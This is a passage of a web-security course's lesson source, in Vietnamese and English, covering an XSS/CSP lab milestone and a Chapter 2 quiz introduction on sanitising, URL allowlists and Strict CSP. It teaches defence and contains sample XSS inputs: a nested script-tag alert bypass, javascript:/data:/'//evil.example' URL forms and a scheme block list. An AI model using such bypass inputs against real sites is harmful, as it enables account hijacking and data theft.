  <li><strong>Thử thách 3 — Ghép DOMPurify thật + Trusted Types trên Next.js:</strong> trong một dự án thử nghiệm Next.js App Router (<a href="/courses/nextjs">khoá Next.js</a>), cài <code>isomorphic-dompurify</code> trong module dùng chung <code>lib/sanitize.ts</code>, tạo chính sách Trusted Types tự định nghĩa <code>dompurify-policy</code> bằng <code>trustedTypes.createPolicy('dompurify-policy', { createHTML: (s) =&gt; DOMPurify.sanitize(s, { RETURN_TRUSTED_TYPE: false }) })</code> — khớp đúng tên chỉ thị <code>trusted-types dompurify-policy</code> mà <code>createStrictCsp</code> phát ra — rồi kiểm chứng Chrome thực thi <code>require-trusted-types-for 'script'</code>.</li>
</ul>

<h3>🛠 Mốc dự án 2 — Lá chắn chống XSS &amp; CSP cho dự án xuyên suốt của bạn</h3>
<p>Bây giờ hãy áp dụng trọn vẹn cả bốn bài của Chương 2 vào đúng đề tài dự án xuyên suốt bạn đã đăng ký ở <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a> và <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a>. Bạn sẽ dựng một <strong>Lá chắn chống XSS &amp; CSP</strong> gồm 4 tầng ngay trong kho mã nguồn của mình và ghi tài liệu nối tiếp Mốc dự án 1.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Mã hoá ngữ cảnh &amp; DOM</span><span class="lz-v">Rà mọi mẫu giao diện, HTML email và điểm nhận DOM trên trình duyệt: không còn <code>innerHTML</code>/<code>document.write</code> nhận dữ liệu chưa tin cậy, giữ văn bản thô sạch trong CSDL và mã hoá theo đúng ngữ cảnh lúc hiển thị.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · Chốt React / Next.js</span><span class="lz-v">Dùng chung một hàm <code>safeHref()</code> cho mọi đường dẫn/chuyển hướng người dùng nhập, cấm trải <code>{...props}</code> thô từ JSON API, thoát <code>&lt;</code> thành <code>&#92;u003c</code> trong SSR JSON-LD và bật luật ESLint <code>react/no-danger</code> + <code>no-script-url</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Làm sạch chuẩn production</span><span class="lz-v">Nếu dự án nhận Markdown hoặc HTML định dạng, luôn chuyển Markdown sang HTML trước rồi đưa qua <strong>DOMPurify</strong> / <strong>sanitize-html</strong> (hoặc <strong>OWASP Java HTML Sanitizer</strong>) với danh sách trắng chặt, <code>ALLOW_DATA_ATTR: false</code>, <code>SANITIZE_NAMED_PROPS: true</code> (tự thêm tiền tố <code>user-content-</code> cho <code>id</code>/<code>name</code>) hoặc <code>FORBID_ATTR: ['id', 'name']</code> nếu muốn xoá hẳn (giống hàm giảng dạy trong lab), và tuyệt đối không sửa chuỗi sau khi làm sạch.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · Strict CSP &amp; Test hồi quy</span><span class="lz-v">Gắn Strict CSP dùng nonce 128-bit riêng mỗi request (bắt đầu ở chế độ <code>Report-Only</code> kèm endpoint <code>/api/csp-report</code> đã lọc nhiễu/che token rồi mới chuyển Enforce) và khoá mọi chốt vá bằng test hồi quy tự động (<a href="/courses/testing">khoá Testing</a>).</span></div>
</div>

<h4>Mốc dự án 2 nghĩa là gì với từng đề tài gợi ý</h4>
<table>
  <thead>
    <tr><th>#</th><th>Đề tài dự án xuyên suốt</th><th>Đầu ra tăng cứng cụ thể ở Mốc 2</th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><strong>LabFlow — API Đặt phòng lab &amp; thiết bị trường học</strong></td><td>Mã hoá ghi chú đặt phòng và mô tả thiết bị lúc hiển thị; kiểm tra link tài liệu/website giảng viên qua <code>safeHref()</code>; bảo vệ trang quản trị khỏi Blind Stored XSS; bật Strict CSP từ chế độ <code>Report-Only</code> cho giao diện đặt phòng.</td></tr>
    <tr><td>2</td><td><strong>MiniLMS — Web bán khoá học &amp; cổng nộp bài</strong></td><td>Làm sạch Markdown/HTML giáo trình bằng <code>DOMPurify</code> / <code>sanitize-html</code> (render trước, lọc danh sách trắng sau); thoát SSR JSON-LD trên trang chi tiết khoá học; chặn <code>javascript:</code> ở link tài liệu đính kèm; gắn Strict CSP dùng nonce cho các trang bài học.</td></tr>
    <tr><td>3</td><td><strong>CampusWallet — Ví điểm nội bộ &amp; thanh toán căng-tin thử</strong></td><td>Không dùng <code>dangerouslySetInnerHTML</code> trên lời nhắn chuyển điểm và biên lai; khoá chặt <code>connect-src 'self'</code> và <code>form-action 'self'</code> chống tuồn dữ liệu thanh toán; rà toàn bộ script trên trang thanh toán (tự host hoặc dùng SRI) + Strict CSP.</td></tr>
    <tr><td>4</td><td><strong>StudyHub — Mạng xã hội hỏi đáp &amp; ghi chú Markdown sinh viên</strong></td><td>Đường ống đầy đủ Markdown → <code>DOMPurify</code> / <code>sanitize-html</code> theo allowlist kèm <code>rel="noopener noreferrer ugc nofollow"</code>; chống DOM Clobbering bằng <code>SANITIZE_NAMED_PROPS: true</code> (tự thêm tiền tố <code>user-content-</code> cho <code>id</code>/<code>name</code>) hoặc <code>FORBID_ATTR: ['id', 'name']</code> nếu muốn xoá hẳn; tách lưu <code>body_md</code> thô và HTML đã làm sạch; bật Strict CSP + Trusted Types.</td></tr>
    <tr><td>5</td><td><strong>ClinicDesk — Cổng đặt lịch &amp; hồ sơ phòng khám nhỏ</strong></td><td>Bảo vệ giao diện bác sĩ/lễ tân khỏi Blind Stored XSS từ ghi chú triệu chứng bệnh nhân; cấm <code>innerHTML</code> thô ở ô tìm kiếm/lọc hồ sơ; siết chặt <code>connect-src 'self'</code> và <code>frame-ancestors 'none'</code> trong Strict CSP để bảo vệ dữ liệu nhạy cảm.</td></tr>
    <tr><td>6</td><td><strong>TeamVault — Cổng chia sẻ tệp &amp; đường dẫn đồ án nhóm</strong></td><td>Kiểm mọi đường dẫn chia sẻ ngoài bằng <code>safeHref()</code> (chặn <code>javascript:</code>, <code>data:</code>, <code>//</code>, <code>/&#92;</code>); làm sạch bản xem trước README Markdown; đảm bảo tệp HTML/SVG tải lên không bao giờ phục vụ nội tuyến dạng nội dung chủ động; triển khai Strict CSP + bộ lọc báo cáo.</td></tr>
    <tr><td>7</td><td><strong>Đề tài tự chọn (do bạn đăng ký)</strong></td><td>Rà tối thiểu 1 trang hiển thị văn bản thường, 1 chốt URL/JSON-LD hoặc cửa thoát React, 1 bề mặt rich-text/Markdown (hoặc giải thích rõ vì sao app chỉ nhận văn bản thuần) và 1 middleware/header CSP; ghi đầy đủ kết quả vào <code>docs/milestone-2-xss-csp.md</code>.</td></tr>
  </tbody>
</table>
<p><strong>Blind Stored XSS (XSS lưu trữ mù) là gì?</strong> (nhắc ở đề tài <em>LabFlow</em> và <em>ClinicDesk</em> bên trên): payload độc được lưu vào CSDL — ví dụ trong ghi chú đặt phòng hoặc triệu chứng bệnh nhân — rồi chỉ phát nổ về sau khi quản trị viên hoặc nhân viên mở trang quản trị nội bộ, nên kẻ tấn công không thấy kết quả ngay trên trình duyệt của mình. Khi kiểm thử, kỹ sư bảo mật dùng công cụ bắt callback như Burp Collaborator hoặc XSS Hunter — <strong>nhưng chỉ chạy trên đúng máy lab của chính bạn</strong>.</p>

<h4>Đầu ra nộp được &amp; tiêu chí hoàn thành Mốc dự án 2</h4>
<div class="callout ok">
  <p><strong>🎯 Đạt khi (Mốc dự án 2):</strong></p>
  <ul>
    <li>Kho mã nguồn có commit hoặc tag (ví dụ <code>milestone-2-xss-csp</code>) chứa các hàm <code>safeHref</code>/làm sạch dùng chung, luật lint bảo mật và middleware Strict CSP.</li>
    <li>CI tự động báo lỗi (fail) ngay khi có mã mới thêm <code>dangerouslySetInnerHTML</code> hoặc <code>href="javascript:"</code> (thực thi bằng luật ESLint <code>react/no-danger</code> và <code>no-script-url</code>, hoặc bộ kiểm tĩnh tương đương cho template engine backend của bạn).</li>
    <li>Tệp <code>docs/milestone-2-xss-csp.md</code> ghi rõ: (a) bảng kiểm kê bề mặt XSS (văn bản thường, URL, Markdown/HTML, JSON-LD), (b) tối thiểu 2 bằng chứng tái hiện trước/sau khi vá chạy cục bộ và (c) chính sách CSP + lộ trình ngâm <code>Report-Only</code>.</li>
    <li>Bộ test hồi quy tự động chạy trên máy bạn với <strong>0 lỗi</strong>, phủ đủ Stored/Reflected/DOM XSS, vượt giao thức <code>safeHref</code>, phá thẻ JSON-LD, làm sạch Markdown và kiểm tra header Strict CSP.</li>
  </ul>
</div>
<p>Hoàn thành Mốc dự án 2 xong, bạn hãy sang <a href="/courses/web-security/learn?lessonSlug=sec-2-6-quiz">Bài 2.6 — Kiểm tra Chương 2 (8 câu)</a> để rèn phản xạ trước khi bước vào <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Chương 3 — Phân quyền hỏng (IDOR / BOLA)</a>.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy <code>node chay/sec-2-5-lab/01-starter-lo-hong.mjs</code> trên máy bạn và xác nhận cả bốn phần khai thác (<code>[1]</code> đến <code>[4]</code>) đều tái hiện rõ nét, đặc biệt là dòng thẻ <code>&lt;script&gt;alert("NESTED_BYPASS")&lt;/script&gt;</code> tự lắp ghép lại sau bước lọc regex.</li>
    <li>Tạo tệp <code>chay/sec-2-5-lab/my-fix.mjs</code> từ khung khởi đầu 8 hàm ở Yêu cầu 6 bên trên (đã ghi sẵn chữ ký và cấu trúc giá trị trả về mà bộ chấm kiểm): <code>renderSearchAndCommentsSafe</code>, <code>safeHref</code>, <code>safeJsonLd</code>, <code>renderAuthorCardAndJsonLdSafe</code>, <code>renderMarkdownNoteSafe</code>, <code>createStrictCsp</code>, <code>evaluateCspAttempt</code> và <code>sanitizeCspReport</code> — hãy tự viết trước khi mở <code>02-loi-giai-va-chuan.mjs</code>.</li>
    <li>Chạy <code>node --test --test-reporter=spec chay/sec-2-5-lab/03-bo-test-cham-diem.mjs</code> trên lời giải chuẩn, rồi đổi dòng 18 của <code>03-bo-test-cham-diem.mjs</code> thành <code>} from './my-fix.mjs';</code> và chạy lại để kiểm chứng <strong>10/10</strong> bài test xanh trên chính mã của bạn.</li>
    <li>Kiểm chứng bộ test hồi quy thật sự bắt được lỗi quay lại: trong <code>02-loi-giai-va-chuan.mjs</code>, tạm comment đúng một dòng <code>.replaceAll('&lt;', '&#92;&#92;u003c')</code> bên trong <code>safeJsonLd</code> rồi chạy lại <code>03-bo-test-cham-diem.mjs</code>. Xác nhận riêng Test #5 chuyển <strong>đỏ</strong> (<code>pass 9, fail 1</code>) trong khi 9 test kia vẫn xanh, rồi mở lại dòng đó để cả 10 test xanh trở lại.</li>
  </ol>
  <p><strong>Đạt khi:</strong> bạn đã tận mắt thấy cả 4 chuỗi khai thác XSS/CSP chạy trên <code>01-starter-lo-hong.mjs</code>, thấy Test #5 bắt trúng lỗi phá thẻ JSON-LD khi tắt <code>.replaceAll('&lt;', '&#92;&#92;u003c')</code>, và kết thúc với <code>tests 10, pass 10, fail 0</code> trên <code>03-bo-test-cham-diem.mjs</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Context-aware output encoding (Mã hoá đầu ra theo ngữ cảnh)</span><span class="v">Mã hoá ký tự đặc biệt đúng theo nơi dữ liệu xuất hiện (văn bản HTML, thuộc tính có ngoặc, JSON-LD trong thẻ script) ngay lúc hiển thị, giữ nguyên dữ liệu thô trong CSDL.</span></div>
  <div class="kv"><span class="k">Session Riding (Mượn phiên đăng nhập)</span><span class="v">Dùng mã JavaScript chèn vào trình duyệt nạn nhân để gửi lệnh API đã đăng nhập kèm sẵn cookie — vượt qua <code>HttpOnly</code> mà không cần đọc <code>document.cookie</code>.</span></div>
  <div class="kv"><span class="k">URL protocol allowlist (Danh sách trắng giao thức URL)</span><span class="v">Chuẩn hoá ký tự điều khiển và khoảng trắng trước khi chỉ cho phép các giao thức an toàn (<code>https:</code>, <code>http:</code>, <code>mailto:</code>) hoặc đường dẫn tương đối một gạch chéo (chặn <code>//</code> và <code>/&#92;</code>).</span></div>
  <div class="kv"><span class="k">JSON-LD breakout (Phá vỏ thẻ JSON-LD)</span><span class="v">Chèn chuỗi <code>&lt;/script&gt;</code> vào dữ liệu JSON nhúng trong thẻ SSR <code>&lt;script type="application/ld+json"&gt;</code> khi lập trình viên quên thoát <code>&lt;</code> thành <code>&#92;u003c</code>.</span></div>
  <div class="kv"><span class="k">DOM Clobbering (Ghi đè biến toàn cục qua DOM)</span><span class="v">Chèn thẻ HTML trông vô hại nhưng mang <code>id</code>/<code>name</code> (như <code>&lt;a id="APP_CONFIG"&gt;</code>) để ghi đè biến trên <code>window</code> — chặn bằng <code>SANITIZE_NAMED_PROPS: true</code> của DOMPurify (tự gắn tiền tố <code>user-content-</code>) hoặc <code>FORBID_ATTR: ['id', 'name']</code> (xoá hẳn, như hàm lab tự viết).</span></div>
  <div class="kv"><span class="k">Strict CSP (Chính sách Bảo mật Nội dung chặt)</span><span class="v">Chính sách CSP tin cậy script dựa trên nonce mật mã 128-bit riêng mỗi request kết hợp <code>'strict-dynamic'</code>, <code>object-src 'none'</code> và <code>base-uri 'none'</code> thay vì danh sách tên miền giòn.</span></div>
  <div class="kv"><span class="k">Report-Only rollout (Triển khai chế độ chỉ báo cáo)</span><span class="v">Bật <code>Content-Security-Policy-Report-Only</code> trước để gom và lọc báo cáo vi phạm thật (bỏ nhiễu extension, che token URL) rồi mới chuyển sang chế độ chặn Enforce.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Truy vấn SQL tham số hoá chỉ chặn SQL injection, không chặn Stored XSS — mọi dữ liệu chưa tin cậy vẫn cần mã hoá đúng ngữ cảnh lúc xuất HTML và dùng điểm nhận văn bản DOM an toàn (<code>textContent</code>) ở phía trình duyệt.</li>
  <li>React và Next.js chỉ tự thoát chữ thường trong JSX, còn lập trình viên phải tự khoá các cửa thoát hiểm: kiểm URL bằng danh sách trắng giao thức (chặn <code>javascript:</code> ngụy trang, <code>data:</code>, <code>//</code>, <code>/&#92;</code>), lọc prop trải bằng danh sách trắng và thoát <code>&lt;</code> trong SSR JSON-LD.</li>
  <li>Bộ lọc HTML bằng regex luôn thua thẻ lồng và thuộc tính sự kiện ngoài <code>&lt;script&gt;</code>; hãy luôn chuyển Markdown sang HTML trước, làm sạch bằng thư viện danh sách trắng chuẩn production (<code>DOMPurify</code> / <code>sanitize-html</code>), chống DOM Clobbering (<code>SANITIZE_NAMED_PROPS: true</code> để gắn tiền tố <code>user-content-</code> cho <code>id</code>/<code>name</code>, hoặc <code>FORBID_ATTR: ['id', 'name']</code> để xoá hẳn) và tuyệt đối không sửa chuỗi HTML sau bước làm sạch.</li>
  <li>Strict CSP dùng nonce ngẫu nhiên 128-bit mỗi request, <code>'strict-dynamic'</code>, <code>object-src 'none'</code>, <code>base-uri 'none'</code> và <code>connect-src 'self'</code> tạo ra lớp dây an toàn thứ hai thực thụ khi một lỗi XSS lọt qua tầng đầu.</li>
  <li>Triển khai CSP an toàn bằng chế độ <code>Content-Security-Policy-Report-Only</code>, lọc nhiễu tiện ích trình duyệt và cắt sạch query token nhạy cảm khỏi báo cáo vi phạm trước khi ghi log.</li>
  <li>Hoàn thành Mốc dự án 2 giúp bạn lắp đủ bốn tầng lá chắn Chương 2 vào ngay kho mã nguồn của mình trước khi sang <a href="/courses/web-security/learn?lessonSlug=sec-2-6-quiz">Bài kiểm tra 2.6</a> và <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Chương 3 (Phân quyền hỏng)</a>.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Scripting Prevention Cheat Sheet</span><span class="lc-sub">Tài liệu tham chiếu chuẩn về mã hoá theo ngữ cảnh, kiểm tra URL, API DOM an toàn và làm sạch HTML.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Content Security Policy Cheat Sheet</span><span class="lc-sub">Mẫu cấu hình thực chiến cho Strict CSP dùng nonce, 'strict-dynamic', Trusted Types và lộ trình Report-Only.</span></span>
</a>
<a class="link-card" href="https://github.com/cure53/DOMPurify" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">DOMPurify (Cure53) — Kho mã nguồn &amp; Tài liệu chính thức</span><span class="lc-sub">Thư viện làm sạch HTML/SVG/MathML chuẩn công nghiệp có chống mXSS, SANITIZE_NAMED_PROPS và hook Trusted Types.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cross-site-scripting" target="_blank" rel="noopener">
  <span class="lc-ico">🔬</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — Cross-site scripting</span><span class="lc-sub">Chuỗi bài lab tương tác về Stored, Reflected, DOM XSS, phá ngữ cảnh và kỹ thuật vượt CSP.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-6-quiz">
  <span class="lc-ico">📝</span>
  <span class="lc-body"><span class="lc-title">Tiếp theo: Bài 2.6 — Kiểm tra Chương 2 (8 câu hỏi)</span><span class="lc-sub">Thử phản xạ của bạn trên 8 tình huống thật về XSS, React/Next.js, làm sạch HTML và CSP trước khi vào Chương 3.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.6 — Chapter 2 quiz|||2.6 — Kiểm tra Chương 2",
      slug: "sec-2-6-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu hỏi tình huống thực tế kiểm tra toàn bộ Chương 2: ba loại XSS và Session Riding dù đã bật HttpOnly, cửa thoát hiểm React/Next.js, làm sạch HTML/Markdown (DOMPurify, sanitize-html, mXSS, DOM Clobbering) và Strict CSP (Nonce/Hash, strict-dynamic, base-uri, Report-Only).",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.6 · Quiz</span>
<h2>Check what stuck across XSS, React/Next.js, HTML Sanitisation, and Strict CSP</h2>
<p class="lead">Eight practical code-review, sanitiser-pipeline, and CSP-rollout scenarios covering all of Chapter 2 (Lessons 2.1 to 2.4 and Lab 2.5). You have 12 minutes — read each snippet like a senior developer reviewing a teammate's pull request before production deploy.</p>

<div class="callout ok">
<p><strong>Target score: 7/8 or higher.</strong> Do not memorize definitions — every question places you inside a realistic student-project or internship (OJT) decision where a "looks-safe" half-fix breaks under attacker input. The four traps that matter most in real work and interviews: thinking parameterized SQL or <code>HttpOnly</code> stops XSS / Session Riding (2.1), thinking React auto-escaping protects <code>href="javascript:"</code>, <code>{...props}</code>, or SSR JSON-LD (2.2), using regex or sanitising <em>before</em> Markdown rendering / mutating HTML afterward (2.3), and deploying weak CSPs with <code>'unsafe-inline'</code>, cached nonces, missing <code>base-uri 'none'</code>, or colliding Nginx/Express headers (2.4). Remember our lab ethics rule: only test XSS payloads on your own local <code>127.0.0.1</code> demo apps.</p>
</div>

<h3>Self-check before you start</h3>
<p>Before clicking start, check honestly whether you can explain these six Chapter 2 habits in your own words — if any bullet feels fuzzy, jump back and review that lesson first:</p>
<ul>
<li>I can tell apart <strong>Stored XSS</strong> (saved in the DB), <strong>Reflected XSS</strong> (bounced from a link), and <strong>DOM-based XSS</strong> (browser-only, e.g. <code>location.hash</code> → <code>innerHTML</code>, invisible to server logs and WAFs), and choose <code>textContent</code> for plain text — review <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>.</li>
<li>I can explain why parameterized SQL stops SQLi (not XSS), and why an <code>HttpOnly</code> cookie still allows <strong>Session Riding</strong> (injected JS silently calling same-origin <code>fetch()</code> with the victim's active session while the tab is open) — review <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>.</li>
<li>I know how React's JSX auto-escaping and <code>$$typeof</code> (an internal React Symbol tag blocking fake JSON objects from posing as JSX elements) protect plain text, and can spot the 5 bypasses: <code>dangerouslySetInnerHTML</code>, <code>href="javascript:"</code> / <code>router.push</code>, <code>ref.current.innerHTML</code>, untrusted <code>{...props}</code>, and unescaped <code>&lt;/script&gt;</code> in SSR JSON-LD (must escape <code>&lt;</code> to <code>&#92;u003c</code>) — review <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2</a>.</li>
<li>I know why <code>!url.startsWith("javascript:")</code> fails against leading <strong>C0 control chars</strong> (invisible ASCII codes 0x00–0x1F), embedded tabs (<code>java&#92;tscript:</code>), <code>data:</code>, or <code>//evil.example</code>, and how to normalize via <strong>WHATWG URL</strong> rules (the browser URL standard) before allowing only <code>http:</code>, <code>https:</code>, <code>mailto:</code>, or a single-slash relative path — review <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2</a>.</li>
<li>I follow the rule <strong>render Markdown to HTML first → sanitise final HTML with DOMPurify/<code>sanitize-html</code> → never edit afterward</strong> (dropping regex), and recognize <strong>mXSS</strong> (HTML that passes a filter safely, then mutates into runnable script when the browser re-parses it) and <strong>DOM Clobbering</strong> (injecting raw <code>&lt;a id="APP_CONFIG"&gt;</code> to shadow global JS variables) — review <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>.</li>
<li>I can configure a <strong>Strict CSP</strong> with a fresh per-request 128-bit nonce (never cached), <code>'strict-dynamic'</code> (lets an already-trusted script load its own child scripts), <code>object-src 'none'</code>, and <code>base-uri 'none'</code>, pair <strong>Trusted Types</strong> (a browser lock on dangerous DOM sinks like <code>innerHTML</code>), and roll out via <code>Report-Only</code> with one CSP owner per route — review <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>.</li>
</ul>

<h3>Chapter 2 mental map in 30 seconds</h3>
<p><strong>Everyday analogy:</strong> imagine a campus loudspeaker room. XSS (Cross-Site Scripting — CWE-79, mapped to <strong>A05:2025 Injection</strong>, previously A03:2021) happens when a student's anonymous sticky note gets read aloud over the PA system as an official order from the dean — everyone in the room obeys it. Every Chapter 2 defence keeps sticky notes strictly separated from official orders: default glass counters in React/Thymeleaf (2.2), a strict parser inspector when rich formatting is genuinely required (2.3), and a cryptographic security seal checked by the browser itself if a slip ever gets past the front desk (2.4).</p>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">2.1 · 3 Types</span>
    <span class="lz-t">Trace Source → Sink</span>
    <span class="lz-d">Distinguish Stored, Reflected, and DOM XSS. Remember <code>HttpOnly</code> does not stop Session Riding; encode right at the exact output context or use <code>textContent</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">2.2 · React/Next</span>
    <span class="lz-t">Guard the escape hatches</span>
    <span class="lz-d">Trust JSX for plain text, never for <code>dangerouslySetInnerHTML</code>, <code>href</code>/<code>router.push</code> URLs, <code>ref.current.innerHTML</code>, <code>{...props}</code>, or unescaped SSR JSON-LD (<code>&#92;u003c</code>).</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">2.3 · Sanitise</span>
    <span class="lz-t">Render → Allowlist → Freeze</span>
    <span class="lz-d">Drop regex blacklists. Render Markdown to HTML first, clean with DOMPurify / <code>sanitize-html</code> (minimal tags, no raw <code>id</code>/<code>name</code>, no <code>svg</code>/<code>math</code>), and never edit HTML afterward.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">2.4 · Strict CSP</span>
    <span class="lz-t">Seatbelt + phased rollout</span>
    <span class="lz-d">Use per-request 128-bit nonces (or hashes) + <code>'strict-dynamic'</code> + <code>object-src 'none'</code> + <code>base-uri 'none'</code>. Start with <code>Report-Only</code>, one owner per route, plus Trusted Types and SRI.</span>
  </div>
</div>

<p>When reviewing any web feature that renders user data (in your capstone project or during OJT), check how all four Chapter 2 defence layers stack together:</p>

<div class="lz-stack">
  <div class="lz-layer">
    <span class="lz-k">Layer 1 · Safe rendering</span>
    <span class="lz-v">Rely on React JSX / Thymeleaf <code>th:text</code> auto-escaping and safe DOM APIs (<code>textContent</code>), avoiding raw HTML concatenation and unquoted attributes.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Layer 2 · Escape-hatch guards</span>
    <span class="lz-v">Enforce WHATWG URL scheme allowlists (blocking <code>javascript:</code>, <code>data:</code>, <code>//</code>, <code>/&#92;</code>), explicit JSX prop allowlists, and JSON-LD escaping (<code>&lt;</code> → <code>&#92;u003c</code>).</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Layer 3 · Parser sanitisation</span>
    <span class="lz-v">When rich HTML/Markdown is required, render first, sanitise with updated DOMPurify / <code>sanitize-html</code> / OWASP Java HTML Sanitizer, block DOM Clobbering, and never mutate output afterward.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Layer 4 · Browser seatbelt</span>
    <span class="lz-v">Ship Strict CSP (fresh nonce + <code>'strict-dynamic'</code> + <code>base-uri 'none'</code> + <code>object-src 'none'</code>), Trusted Types, <code>HttpOnly</code> cookies, <code>nosniff</code>, and SRI for third-party scripts.</span>
  </div>
</div>

<h3>At work: a real pull-request review</h3>
<p>Picture a sprint at your OJT company where a teammate opens a pull request adding "Markdown course reviews + reviewer website link + JSON-LD SEO snippet" on a Next.js + Express app behind Nginx. Everything renders nicely on localhost, yet a senior engineer pauses the merge with three focused Chapter 2 comments:</p>
<ul>
<li><strong>Escape hatches (2.2):</strong> <em>"Validate <code>reviewer.website</code> through our shared WHATWG URL allowlist (<code>http:</code>/<code>https:</code> only) instead of <code>!url.startsWith('javascript:')</code>, and pass the JSON-LD object through <code>safeJsonLd()</code> so a review containing <code>&lt;/script&gt;</code> cannot break out of SSR."</em></li>
<li><strong>Sanitisation order (2.3):</strong> <em>"You called DOMPurify on the raw Markdown string before <code>marked.parse()</code> and then replaced <code>{{VERIFIED}}</code> afterward — flip the order to render Markdown first, sanitise the final HTML with our locked profile (no <code>svg</code>/<code>math</code>/<code>id</code>/<code>name</code>, adding <code>rel="noopener noreferrer ugc nofollow"</code>), and treat the output as immutable."</em></li>
<li><strong>CSP ownership &amp; rollout (2.4):</strong> <em>"Do not add <code>'unsafe-inline'</code> to Nginx just to silence the console, and do not send a static Nginx CSP on top of Next.js's nonce CSP — let Next.js own the dynamic route with a fresh 128-bit nonce, include <code>base-uri 'none'</code>, and soak changes in <code>Report-Only</code> before switching to Enforce."</em></li>
</ul>

<h3>What interviewers will ask</h3>
<p>These three XSS &amp; CSP questions show up constantly in OJT, frontend, and full-stack backend interviews — nail the one-line core answer before expanding:</p>
<ul>
<li><strong>"We already enabled <code>HttpOnly</code> on our session cookies — why is XSS still critical?"</strong> — <code>HttpOnly</code> only stops JavaScript from copying the raw cookie string out of <code>document.cookie</code>; while the victim's tab is open, XSS still performs Session Riding (authenticated same-origin <code>fetch()</code> calls), reads CSRF tokens from the DOM, logs keystrokes, and can hijack admin accounts.</li>
<li><strong>"We use React and only allow Markdown, not raw HTML — are we safe from XSS?"</strong> — No: React does not protect <code>dangerouslySetInnerHTML</code>, <code>href="javascript:"</code>, <code>ref.current.innerHTML</code>, <code>{...props}</code>, or unescaped SSR JSON-LD; and Markdown allows raw HTML by default plus pure Markdown <code>[link](javascript:...)</code>, so you must render first and sanitise the final HTML with an allowlist parser like DOMPurify (or render via safe React elements without raw HTML).</li>
<li><strong>"Why do modern teams prefer Strict CSP (nonce + <code>'strict-dynamic'</code>) over a host allowlist like <code>script-src 'self' https://cdn.example.com</code>?"</strong> — Host allowlists are routinely bypassed by JSONP endpoints, script gadgets on shared CDNs, or user-uploaded files on <code>'self'</code>; Strict CSP trusts only scripts carrying an unguessable per-request 128-bit nonce (plus <code>object-src 'none'</code> and <code>base-uri 'none'</code>) and automatically propagates trust to scripts dynamically loaded by them.</li>
</ul>

<div class="pitfall co-tieu-de">
  <p><strong>Trap — assuming one "security layer" covers the whole XSS chain.</strong> The most common mistakes in this quiz (and in real production codebases) come from four false comforts: believing parameterized SQL or <code>HttpOnly</code> neutralizes XSS; believing React auto-escapes URLs, spread props, and SSR JSON-LD; believing a quick regex or sanitising <em>before</em> Markdown rendering stops payloads; and believing a CSP with <code>'unsafe-inline'</code>, a startup-cached nonce, or no <code>base-uri 'none'</code> still blocks script execution. Always trace the exact byte path from untrusted input to the browser's HTML/JS parser.</p>
</div>

<div class="note-ct">
  <p><strong>How to use your score:</strong> Every missed question points straight back to a specific Chapter 2 lesson and runnable Node.js demo — Q1–2 map to <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1 (Three kinds of XSS)</a>, Q3–4 to <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2 (XSS in React and Next.js)</a>, Q5–6 to <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3 (Sanitising HTML and Markdown)</a>, and Q7–8 to <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4 (Content Security Policy)</a>. Real-world history backs every question here — from the Samy Worm on MySpace (10/2005) and TweetDeck XSS Worm (06/2014), through React SSR <code>CVE-2018-6341</code> (08/2018), Next.js <code>next/script</code> <code>CVE-2026-44580</code> (05/2026), and DOMPurify mXSS <code>CVE-2020-26870</code> (09/2020), to Google's ACM CCS 2016 CSP study and British Airways / Magecart (08–09/2018), plus real student-project lessons (presigned R2 upload routes that accepted HTML/SVG/JS — caught and reproduced safely in a local MinIO lab before any production exploitation — and moving a browser-side API key behind a backend proxy, which simultaneously kept <code>connect-src 'self'</code> tight).</p>
</div>

